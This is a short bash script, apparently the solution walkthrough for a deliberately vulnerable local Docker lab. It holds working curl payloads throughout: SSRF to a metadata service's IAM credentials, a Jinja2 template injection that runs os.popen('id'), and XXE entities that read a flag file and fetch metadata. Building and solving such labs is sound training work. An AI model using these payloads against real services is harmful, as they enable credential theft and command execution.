#!/usr/bin/env bash
# Walkthrough of every bug. Run after `docker compose up -d --build`.
set -e
B=http://127.0.0.1:8013
echo "== SSRF: reach the metadata service through the app =="
curl -s "$B/preview?url=http://metadata:8099/latest/meta-data/iam/security-credentials/webapp"; echo
echo "== SSTI: evaluate {{7*7}} =="
curl -s --get "$B/hello" --data-urlencode 'name={{7*7}}'; echo
echo "== SSTI to command execution (prints id) =="
curl -s --get "$B/hello" --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('id').read() }}"; echo
echo "== XXE: read the server's flag file =="
curl -s -X POST -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///app/flag.txt">]><r>&x;</r>' "$B/xml"; echo
echo "== XXE to SSRF: pull the metadata through the XML parser =="
curl -s -X POST -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://metadata:8099/latest/meta-data/iam/security-credentials/webapp">]><r>&x;</r>' "$B/xml"; echo
